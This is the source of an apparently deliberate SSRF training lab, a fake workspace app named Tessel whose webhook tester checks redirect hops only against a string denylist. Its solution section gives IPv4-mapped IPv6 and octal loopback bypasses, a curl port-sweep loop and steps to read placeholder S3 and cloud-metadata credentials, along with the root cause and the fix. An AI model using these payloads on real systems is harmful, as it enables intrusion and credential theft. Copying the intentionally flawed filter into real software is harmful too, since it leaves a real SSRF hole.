"""Tessel - team workspace with outgoing webhooks."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago

KEY = "tessel"
NAME = "Tessel"
PORT = 8311
THEME = "tessel"
SERVER = "nginx/1.25.3"
TAGLINE = "team workspace - denylist blocks the spelling, not the address"
COOKIE = "tessel_ws"

SOLUTION = {
    "title": "Webhook redirects are re-validated - against a list of address spellings, "
             "which IPv4-mapped IPv6 and octal are not on.",
    "severity": "high",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://medium.com/@red_darkin/a-real-ssrf-story-from-hackerone-featuring-"
              "ipv6-redirects-9aa5e2ad8c2e",
    "accounts": [("j.okafor@vireolabs.test", "Workspace owner (you)")],
    "root_cause":
        "<p>This filter is better than most, which is what makes it worth studying. "
        "Redirects <em>are</em> followed and every hop <em>is</em> re-checked - the "
        "mistake that kills most webhook implementations was avoided here.</p>"
        "<p>What it re-checks with is a list of strings. <code>127.0.0.1</code>, "
        "<code>localhost</code>, <code>0.0.0.0</code>, anything starting "
        "<code>10.</code>, <code>192.168.</code> or <code>169.254.</code>. Decimal is "
        "caught too, because somebody had read a bypass cheatsheet. But "
        "<code>[::ffff:7f00:1]</code> is the loopback written as an IPv4-mapped IPv6 "
        "literal, <code>0177.0.0.1</code> is the loopback written in octal, and neither "
        "appears on any list of strings because the list can only ever hold the forms "
        "somebody thought of.</p>"
        "<p>The scheme check has a narrower hole: the webhook field requires https, but "
        "that requirement is only applied to the URL you save. After a redirect, the "
        "scheme is not looked at again.</p>",
    "code":
        "# apps/tessel.py  ->  _denied() / deliver()\n"
        "BLOCKED = (\"127.0.0.1\", \"localhost\", \"0.0.0.0\", \"::1\", \"[::1]\",\n"
        "           \"2130706433\", \"3232235521\", \"2852039166\",   # decimal forms\n"
        "           \"10.\", \"192.168.\", \"169.254.\", \"172.16.\", ...)\n"
        "\n"
        "def _gate(url, host, ip, hop):\n"
        "    if _denied(host):                  # <-- string match on every hop,\n"
        "        return \"destination not permitted\"   #     never on the resolved address\n"
        "    if hop == 0 and scheme != \"https\":\n"
        "        return \"webhooks must use https\"\n"
        "    return None",
    "steps": [
        "Open <b>Settings &rarr; Webhooks</b>, add a destination and press <b>Send test "
        "event</b>. The result shows the status code and the first part of the response, "
        "so anything you can reach, you can read.",
        "Map the filter before trying to beat it. <code>https://127.0.0.1/</code>, "
        "<code>https://localhost/</code>, <code>https://10.0.0.1/</code>, "
        "<code>https://169.254.169.254/</code> - refused. So is "
        "<code>https://2130706433/</code>, which tells you somebody has thought about "
        "decimal notation. Also note the scheme rule: <code>http://</code> anything is "
        "refused outright.",
        "Test whether redirects are followed and whether they are re-checked. Set your "
        "Pingwire listener (port 8320) to <b>302</b> with Location "
        "<code>http://127.0.0.1:5000/</code> and send a test event to it. The redirect "
        "is followed and then <i>refused</i> - so unlike most implementations, this one "
        "revalidates. Good. Now you know exactly what you are fighting: the string list, "
        "at every hop.",
        "Write the same address a way the list does not contain. Repoint the listener at "
        "<code>http://[::ffff:7f00:1]:5000/</code> - the IPv4-mapped IPv6 form of "
        "127.0.0.1 - and send the test event again. It goes through. "
        "<code>http://0177.0.0.1:5000/</code> works too.",
        "Sweep. Change the port on the listener and resend; open ports answer, closed "
        "ones come back refused instantly, filtered ones run to the timeout. You will "
        "find <b>5000</b>, <b>5012</b>, <b>8090</b>, <b>8126</b> and <b>24220</b>.",
        "24220 is the Fluentd monitor agent. "
        "<code>http://[::ffff:7f00:1]:24220/api/plugins.json</code> returns the running "
        "log pipeline including the output plugin's S3 credentials. 5012 is an internal "
        "admin API that lists every workspace and its owner. Finish with the metadata "
        "service the same way - <code>http://[::ffff:a9fe:a9fe]/latest/meta-data/</code> "
        "- which is the literal payload from the original report.",
    ],
    "requests": [
        ("Refused - every spelling on the list",
         "POST /api/v1/webhooks/test HTTP/1.1\nHost: 127.0.0.1.nip.io:8311\n"
         "Content-Type: application/json\nCookie: tessel_ws=<session>\n\n"
         "{\"url\":\"https://2130706433/\"}"),
        ("Redirect IS revalidated - point the listener at 127.0.0.1 and watch it fail",
         "POST /api/config HTTP/1.1\nHost: 127.0.0.1.nip.io:8320\n"
         "Content-Type: application/json\n\n"
         "{\"id\":\"YOURID\",\"mode\":\"302\",\"location\":\"http://127.0.0.1:5000/\"}"),
        ("The bypass - same address, unlisted spelling",
         "POST /api/config HTTP/1.1\nHost: 127.0.0.1.nip.io:8320\n"
         "Content-Type: application/json\n\n"
         "{\"id\":\"YOURID\",\"mode\":\"302\","
         "\"location\":\"http://[::ffff:7f00:1]:5000/\"}"),
        ("Fire it",
         "POST /api/v1/webhooks/test HTTP/1.1\nHost: 127.0.0.1.nip.io:8311\n"
         "Content-Type: application/json\nCookie: tessel_ws=<session>\n\n"
         "{\"url\":\"https://YOURID.oast.pingwire.test/hook\"}"),
        ("Port sweep (change the Location, resend, read the status)",
         "for p in 22 80 5000 5012 6379 8090 8126 9200 24220; do\n"
         "  curl -s http://127.0.0.1.nip.io:8320/api/config "
         "-H 'Content-Type: application/json' \\\n"
         "    -d \"{\\\"id\\\":\\\"YOURID\\\",\\\"mode\\\":\\\"302\\\","
         "\\\"location\\\":\\\"http://[::ffff:7f00:1]:$p/\\\"}\" >/dev/null\n"
         "  echo -n \"$p \"; curl -s http://127.0.0.1.nip.io:8311/api/v1/webhooks/test "
         "-b 'tessel_ws=<session>' \\\n"
         "    -H 'Content-Type: application/json' "
         "-d '{\"url\":\"https://YOURID.oast.pingwire.test/h\"}'; echo\n"
         "done"),
        ("The prize",
         "# listener Location: http://[::ffff:7f00:1]:24220/api/plugins.json\n"
         "curl -s http://127.0.0.1.nip.io:8311/api/v1/webhooks/test "
         "-b 'tessel_ws=<session>' \\\n"
         "  -H 'Content-Type: application/json' "
         "-d '{\"url\":\"https://YOURID.oast.pingwire.test/h\"}'"),
    ],
    "impact":
        "<p>Read access to every service bound to the application host's loopback "
        "interface, none of which expects an untrusted caller: an internal admin API "
        "that lists all workspaces and owners, a metrics agent, and a log pipeline whose "
        "configuration contains the S3 credentials it ships logs with. The metadata "
        "service is reachable by the same route.</p>"
        "<p>The original report was downgraded on severity and still paid $2,500. The "
        "port map was built by hand, because the timing was too inconsistent for a "
        "scanner - worth remembering when automation gives you nothing.</p>",
    "fix":
        "<p>The patched build stops asking what the destination is called and starts "
        "asking where it goes: every hop is resolved and the resulting address is "
        "checked against reserved ranges numerically. Every spelling of 127.0.0.1 "
        "normalises to the same four bytes, so there is nothing left to be clever "
        "with. The https requirement is applied to redirect targets too.</p>",
}

FLUENTD_PLUGINS = """{"plugins":[
 {"plugin_id":"object:2ae0","type":"tail","config":{"path":"/var/log/tessel/*.log","tag":"app"}},
 {"plugin_id":"object:2b14","type":"s3","config":{
   "aws_key_id":"AKIAEXAMPLE6QW3TKPNXR",
   "aws_sec_key":"Kd7RqZmXt0BvYcE5nLpA1sWfHu8OiJgQrN6Tzxyb",
   "s3_bucket":"tessel-logs-prod","s3_region":"eu-central-1",
   "path":"logs/%Y/%m/%d/"}},
 {"plugin_id":"object:2c08","type":"forward","config":{"host":"log-agg.tessel.internal","port":24224}}
]}"""

ADMIN_WORKSPACES = """{"workspaces":[
 {"id":"ws_4417","name":"Vireo Labs","owner":"j.okafor@vireolabs.test","seats":42,"plan":"business"},
 {"id":"ws_8820","name":"Halden Group","owner":"m.eriksen@halden.test","seats":310,"plan":"enterprise"},
 {"id":"ws_1204","name":"Fernbrook Coffee","owner":"ops@fernbrook.test","seats":8,"plan":"free"},
 {"id":"ws_9931","name":"Kestrel Logistics","owner":"it@kestrel-log.test","seats":118,"plan":"business"}
],"total":2841,"internal_api_version":"5.2"}"""

NET = {
    "hosts": {"log-agg.tessel.internal": "10.44.9.2"},
    "services": {
        "127.0.0.1:5000": core.static_service({
            "/": '{"service":"tessel-core","env":"production","routes":42}',
            "/healthz": '{"ok":true}',
        }, not_found_body='{"error":"not found"}'),
        "127.0.0.1:5012": core.static_service({
            "/": '{"service":"tessel-admin-internal","auth":"network-trusted"}',
            "/v1/workspaces": ADMIN_WORKSPACES,
        }, not_found_body='{"error":"not found"}'),
        "127.0.0.1:8090": core.static_service({
            "/": "<html><title>Tessel Ops</title><body><h1>Ops console</h1>"
                 "<p>Deploys, feature flags, incident tooling.</p></body></html>",
        }, not_found_body="<html><body>404</body></html>"),
        "127.0.0.1:8126": core.static_service({
            "/": "statsd admin. commands: stats, counters, timers, gauges",
            "/stats": "uptime: 411204\nmessages.last_msg_seen: 0\ngraphite.last_flush: 1",
        }, not_found_body="ERROR"),
        "127.0.0.1:24220": core.static_service({
            "/api/plugins.json": FLUENTD_PLUGINS,
            "/api/config.json": '{"pid":1204,"ppid":1,"version":"1.16.3"}',
        }, not_found_body='{"message":"'"'"'/'"'"' is not found"}'),
        "169.254.169.254:80": core.aws_imds("tessel-app", {
            "Code": "Success", "Type": "AWS-HMAC",
            "AccessKeyId": "ASIAEXAMPLE84LZDQ2RW3",
            "SecretAccessKey": "H1iOjGn6QtRzXbYq2NfR8xLc0BvJmZ4pKdEy7WsU",
            "Token": "IQoJb3JpZ2luX2VjELcaCWV1LWNlbnRyYWwtMSJIMEYCIQDq2XvKwRn",
            "Expiration": "2026-08-18T16:41:29Z"}, ""),
    },
    "blackhole": ["127.0.0.1:9000", "127.0.0.1:11211"],
}

BLOCKED = ("127.0.0.1", "127.1", "localhost", "0.0.0.0", "0", "::1", "[::1]",
           "2130706433", "3232235521", "2852039166", "167772161",
           "metadata.google.internal", "169.254.169.254",
           "10.", "192.168.", "169.254.",
           "172.16.", "172.17.", "172.18.", "172.19.", "172.20.", "172.21.",
           "172.22.", "172.23.", "172.24.", "172.25.", "172.26.", "172.27.",
           "172.28.", "172.29.", "172.30.", "172.31.")


def _denied(host):
    h = (host or "").strip().lower().strip("[]")
    for bad in BLOCKED:
        if h == bad or (bad.endswith(".") and h.startswith(bad)):
            return True
    return False


def deliver(url, event="ping"):
    """Send a test event. The gate below runs on every hop - it just runs on
    the wrong thing."""

    def _gate(u, host, ip, hop):
        scheme, h, port, path = core.split_url(u)
        if core.fixed(KEY):
            if scheme != "https":
                return "webhook destinations must use https"
            if core.is_private(ip or ""):
                return "destination not permitted"
            return None
        # shipped build
        if hop == 0 and scheme != "https":
            return "webhook destinations must use https"
        if _denied(host):
            return "destination not permitted"
        return None

    f = core.vfetch(url, NET, timeout=6.0, max_redirects=4, on_hop=_gate, source=NAME,
                    headers={"user-agent": "Tessel-Webhooks/2 (+https://tessel.app)",
                             "x-tessel-event": event, "content-type": "application/json"})
    if f.error == "blocked":
        return {"delivered": False, "error": f.detail, "chain": f.hops}, 400
    if f.error:
        return {"delivered": False, "error": f.detail or f.error,
                "chain": f.hops, "elapsed_ms": int(f.elapsed * 1000)}, 502
    return {"delivered": True, "status": f.status, "chain": f.hops,
            "elapsed_ms": int(f.elapsed * 1000), "response": f.body[:4000]}, 200


def seed():
    t = now()
    return {
        "workspace": {"name": "Vireo Labs", "id": "ws_4417", "seats": 42,
                      "plan": "Business"},
        "users": {"j.okafor@vireolabs.test": {
            "id": "u_4417a", "name": "Jide Okafor", "email": "j.okafor@vireolabs.test",
            "pw": core.PASSWORD, "role": "Workspace owner", "joined": t - 300 * 86400}},
        "channels": [("#general", 42, t - 600), ("#engineering", 31, t - 1400),
                     ("#incidents", 12, t - 240), ("#tender-4417", 6, t - 86400)],
        "webhooks": [
            {"id": "wh_2a41", "name": "Deploy notifications",
             "url": "https://example.com/tessel/deploys", "events": "deploy.*",
             "state": "active", "last": t - 3200},
            {"id": "wh_9c07", "name": "Incident bridge",
             "url": "https://example.com/oncall", "events": "incident.*",
             "state": "active", "last": t - 86400},
        ],
        "messages": [
            ("#incidents", "Mette Eriksen", "Latency on the EU cluster is back to "
                                            "normal, closing INC-20418.", t - 240),
            ("#engineering", "Tomasz Kowalczyk", "Webhook retries are landing twice "
                                                 "when the receiver 500s - raised "
                                                 "TES-1194.", t - 1400),
            ("#tender-4417", "Jide Okafor", "Margin on the Brayford tender is 11.2%, "
                                            "do not share outside this channel.",
             t - 86400),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.ts-side{width:210px;flex:none;background:#2b2b52;color:#d9d9f0;padding:16px 12px}
.ts-ws{font-weight:700;font-size:15px;padding:0 8px 14px;color:#fff}
.ts-side a{display:block;padding:5px 10px;border-radius:6px;color:#b9b9dd;
 font-size:13.5px}
.ts-side a:hover,.ts-side a.on{background:rgba(255,255,255,.11);color:#fff;
 text-decoration:none}
.ts-sec{font-size:11px;text-transform:uppercase;letter-spacing:.07em;color:#8f8fc0;
 padding:14px 10px 5px}
.msg{display:flex;gap:11px;padding:10px 0;border-bottom:1px solid var(--border)}
.msg:last-child{border-bottom:none}
.ts-out{background:#0f0f1e;color:#d9d9f0;border-radius:8px;padding:12px 14px;
 font-family:'JetBrains Mono',monospace;font-size:12px;white-space:pre-wrap;
 word-break:break-word;max-height:340px;overflow:auto}
</style>"""


def _shell(me, active, title, inner):
    db = _db()
    chans = "".join("<a href=\"/\">" + esc(c) + "</a>" for c, _n, _t in db["channels"])
    body = ("<div class=\"side\"><div class=\"ts-side\">"
            "<div class=\"ts-ws\">" + esc(db["workspace"]["name"]) + "</div>"
            "<a class=\"" + ("on" if active == "/" else "") + "\" href=\"/\">Activity</a>"
            "<a class=\"" + ("on" if active == "/settings" else "") + "\" "
            "href=\"/settings\">Settings</a>"
            "<div class=\"ts-sec\">Channels</div>" + chans
            + "<div class=\"ts-sec\">You</div><a href=\"/logout\">Sign out</a>"
            "</div><div class=\"side-main\"><div class=\"topbar\"><b>" + esc(title)
            + "</b><div class=\"grow\"></div><div class=\"avatar\">"
            + esc(core.initials(me["name"])) + "</div>"
            "<span class=\"small\">" + esc(me["name"]) + "</span></div>"
            "<div class=\"wrap\">" + inner + "</div></div></div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div style=\"font-size:27px;font-weight:750;color:#4f46e5\">tessel</div>"
            "<div class=\"small\">Sign in to your workspace</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("We could not sign you in with those details.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/api/v1/webhooks/test" and req.method == "POST":
        d = req.data()
        body, code = deliver((d.get("url") or "").strip(),
                             d.get("event") or "webhook.test")
        return json_resp(body, code)

    if p == "/settings":
        if req.method == "POST":
            url = req.f("url", "").strip()
            if url:
                db["webhooks"].append({"id": "wh_" + core.uid8()[:4],
                                       "name": req.f("name", "").strip() or "Webhook",
                                       "url": url, "events": req.f("events", "*"),
                                       "state": "active", "last": 0})
            return redirect("/settings")
        rows = "".join("<tr><td><b>" + esc(w["name"]) + "</b>"
                       "<div class=\"tiny mono\">" + esc(w["id"]) + "</div></td>"
                       "<td class=\"mono small\" style=\"word-break:break-all\">"
                       + esc(w["url"]) + "</td><td class=\"small\">" + esc(w["events"])
                       + "</td><td class=\"small\">" + (ago(w["last"]) if w["last"]
                                                        else "never") + "</td>"
                       "<td class=\"right\"><button class=\"btn sm ghost\" "
                       "onclick=\"tstest(this,'" + esc(w["url"]).replace("'", "")
                       + "')\">Send test event</button></td></tr>"
                       for w in db["webhooks"])
        inner = ("<h1>Webhooks</h1>"
                 "<p class=\"small\">Tessel posts workspace events to your endpoint. "
                 "Destinations must be https.</p>"
                 "<div class=\"card\"><table><tr><th>Webhook</th><th>Destination</th>"
                 "<th>Events</th><th>Last delivery</th><th></th></tr>" + rows
                 + "</table></div>"
                 "<div class=\"card\"><div class=\"card-h\">Add a webhook</div>"
                 "<div class=\"card-b\"><form method=\"post\" class=\"grid g3\">"
                 "<div class=\"field\"><label>Name</label>"
                 "<input class=\"input\" name=\"name\"></div>"
                 "<div class=\"field\"><label>Destination URL</label>"
                 "<input class=\"input mono\" name=\"url\" "
                 "placeholder=\"https://example.com/hook\"></div>"
                 "<div class=\"field\"><label>Events</label>"
                 "<input class=\"input\" name=\"events\" value=\"*\"></div>"
                 "<div><button class=\"btn\">Add webhook</button></div>"
                 "</form></div></div>"
                 "<div class=\"card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Delivery result</div><div class=\"card-b\">"
                 "<div class=\"ts-out\" id=\"ob\"></div></div></div>"
                 "<script>function tstest(b,u){var o=document.getElementById('o'),"
                 "x=document.getElementById('ob');o.style.display='';"
                 "x.textContent='sending...';b.disabled=true;"
                 "fetch('/api/v1/webhooks/test',{method:'POST',"
                 "headers:{'Content-Type':'application/json'},"
                 "body:JSON.stringify({url:u})})"
                 ".then(function(r){return r.text()}).then(function(t){x.textContent=t;"
                 "b.disabled=false});}</script>")
        return _shell(me, "/settings", "Settings", inner)

    if p == "/":
        msgs = "".join("<div class=\"msg\"><div class=\"avatar\">"
                       + esc(core.initials(who)) + "</div><div><b>" + esc(who)
                       + "</b> <span class=\"tiny\">" + esc(ch) + " &middot; " + ago(t)
                       + "</span><div>" + esc(txt) + "</div></div></div>"
                       for ch, who, txt, t in db["messages"])
        inner = ("<h1>Activity</h1>"
                 "<div class=\"grid g4\" style=\"margin:0 0 16px\">"
                 "<div class=\"card stat\"><div class=\"k\">Seats</div><div class=\"v\">"
                 + str(db["workspace"]["seats"]) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Channels</div>"
                 "<div class=\"v\">" + str(len(db["channels"])) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Webhooks</div>"
                 "<div class=\"v\">" + str(len(db["webhooks"])) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Plan</div>"
                 "<div class=\"v\" style=\"font-size:18px\">"
                 + esc(db["workspace"]["plan"]) + "</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Recent messages</div>"
                 "<div class=\"card-b\">" + msgs + "</div></div>")
        return _shell(me, "/", "Activity", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
